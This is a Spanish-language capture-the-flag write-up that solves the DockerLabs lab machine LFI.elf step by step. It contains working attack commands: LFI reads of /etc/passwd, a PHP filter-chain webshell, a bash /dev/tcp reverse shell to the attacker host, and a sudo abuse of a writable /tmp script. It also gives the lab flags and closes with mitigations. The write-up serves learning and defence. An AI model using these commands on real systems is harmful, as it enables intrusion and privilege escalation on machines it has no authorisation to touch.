LFI.elf — DockerLabs · Writeup

Resolución completa, paso a paso, de la máquina LFI.elf de DockerLabs.

Ruta de ataque: Reconocimiento → LFI → divulgación de código con php://filter → RCE por PHP Filter Chains → shell www-data → usuario lin → root.

Plataforma	DockerLabs	Dificultad	Media
Atacante (Kali)	172.17.0.1	Víctima	172.17.0.2

La máquina es un contenedor Docker. Tras desplegarla, expone un único servicio web que será nuestro punto de entrada.

1. Reconocimiento

Escaneo completo de puertos y detección de versiones:

nmap -p- -sV --open -T4 172.17.0.2
-p- escanea los 65535 puertos TCP.
-sV identifica servicio y versión.
--open solo puertos abiertos; -T4 acelera.

Único puerto abierto: 80/tcp — Apache httpd 2.4.58 (Ubuntu). SSH cerrado → todo el ataque entra por la web.

2. Enumeración web y descubrimiento del LFI

La aplicación ("CTF LFI.elf") carga sus secciones mediante el parámetro search de index.php:

http://172.17.0.2/index.php?search=<pagina>

Que un parámetro controle qué fichero se incluye es un patrón típico de Local File Inclusion (LFI). Lo confirmamos leyendo /etc/passwd:

curl -s "http://172.17.0.2/index.php?search=/etc/passwd"

El servidor devuelve el contenido de /etc/passwd → LFI confirmado. Además revela un usuario interesante: lin (uid 1001, shell /bin/bash).

3. Divulgación de código fuente con php://filter

Para leer el código PHP sin que el servidor lo ejecute usamos el wrapper php://filter con convert.base64-encode, que devuelve el fichero en Base64:

curl -s "http://172.17.0.2/index.php?search=php://filter/convert.base64-encode/resource=index.php" \
  | grep -oE "[A-Za-z0-9+/=]{80,}" | base64 -d

El código confirma el fallo — la entrada del usuario llega sin filtrar a include():

if (isset($_GET['search'])) {
    $page = $_GET['search'];
    // Código vulnerable a LFI
    include($page);
} else {
    include("pages/home.php");
}
4. Búsqueda de credenciales

Enumerando el servidor encontramos, fuera del webroot, un directorio oculto /var/www/.secret_www-data y, dentro del webroot, un secret.txt:

/var/www/html/secret.txt — nota dirigida a "agent lin".
/var/www/.secret_www-data/.passwd/passwords.txt → lin:agentelinsecreto
/var/www/.secret_www-data/agenda.txt → una lista de ~100 palabras.

⚠️ El señuelo: el agenda.txt parece un diccionario para fuerza bruta, pero es un cebo: ninguna de sus palabras es la contraseña. La credencial buena es la de passwords.txt.

5. De LFI a RCE con PHP Filter Chains

Las vías clásicas (data://, php://input) no funcionan porque allow_url_include está desactivado. La solución es la técnica de PHP Filter Chains: encadenando filtros de conversión sobre php://filter se construye, byte a byte, un payload PHP arbitrario que el include() acabará ejecutando.

Generamos la cadena con php_filter_chain_generator de Synacktiv, inyectando un webshell mínimo que ejecuta el parámetro cmd:

python3 php_filter_chain_generator.py --chain '<?php system($_GET["cmd"]);die(); ?>' \
  | grep '^php://filter' > chain.txt

Cada petición lleva la cadena en search y el comando en cmd:

CHAIN=$(cat chain.txt)
curl -s -G "http://172.17.0.2/index.php" \
  --data-urlencode "search=$CHAIN" \
  --data-urlencode "cmd=id; whoami; hostname"

Ejecución de comandos conseguida como www-data en el contenedor 446a4126e498.

6. Reverse shell como www-data

Ponemos un listener en Kali y lanzamos una reverse shell a través del RCE:

# En Kali (atacante):
nc -lvnp 4444

# Comando enviado a la víctima (parámetro cmd):
bash -c 'bash -i >& /dev/tcp/172.17.0.1/4444 0>&1'

Shell interactiva como www-data@446a4126e498. La estabilizamos para poder usar su:

python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
7. Escalada de privilegios: www-data → lin

Ignoramos el señuelo agenda.txt y usamos la credencial válida de passwords.txt:

su lin
# Contraseña: agentelinsecreto

Somos lin (uid=1001).

Flag de usuario
cat /home/lin/user.txt
# ed87c5c288f4909dde74cd499acbce92
8. Escalada de privilegios: lin → root

Revisamos los permisos sudo de lin:

sudo -l
User lin may run the following commands on 446a4126e498:
    (ALL) NOPASSWD: /tmp/script.sh

🔑 La vulnerabilidad: sudo permite ejecutar /tmp/script.sh como root sin contraseña, pero /tmp es escribible por cualquiera y el script no es de root. Lo creamos nosotros con lo que queramos y lo lanzamos como root.

printf '#!/bin/bash\nbash -p\n' > /tmp/script.sh
chmod +x /tmp/script.sh
sudo /tmp/script.sh
id   # uid=0(root)

uid=0(root) — control total de la máquina.

Flag de root
cat /root/root.txt
# 2d264e1f92a8230d442750d69fba4cc5
Resumen de la cadena de ataque
Reconocimiento: único servicio, Apache 2.4.58 (puerto 80).
LFI en index.php?search= (include($_GET['search']) sin sanitizar) → lectura de ficheros arbitrarios.
Divulgación de código con php://filter → credenciales (y descarte del señuelo agenda.txt).
RCE por PHP Filter Chains (con allow_url_include off) → shell www-data.
www-data → lin con la contraseña agentelinsecreto.
lin → root abusando de sudo NOPASSWD sobre un script en /tmp (world-writable).
Flags
Flag	Valor
Usuario (lin)	ed87c5c288f4909dde74cd499acbce92
Root	2d264e1f92a8230d442750d69fba4cc5
Mitigaciones
LFI: nunca pasar entrada del usuario a include()/require(). Usar lista blanca de páginas y deshabilitar wrappers peligrosos.
Credenciales: no almacenarlas en ficheros legibles por el servidor web ni en el webroot.
Reutilización: evitar que la contraseña de un usuario real aparezca en ficheros de la app.
sudo: NOPASSWD sobre un script en una ruta escribible (/tmp) es crítico; el script debe ser de root, no modificable por el usuario y fuera de directorios world-writable.
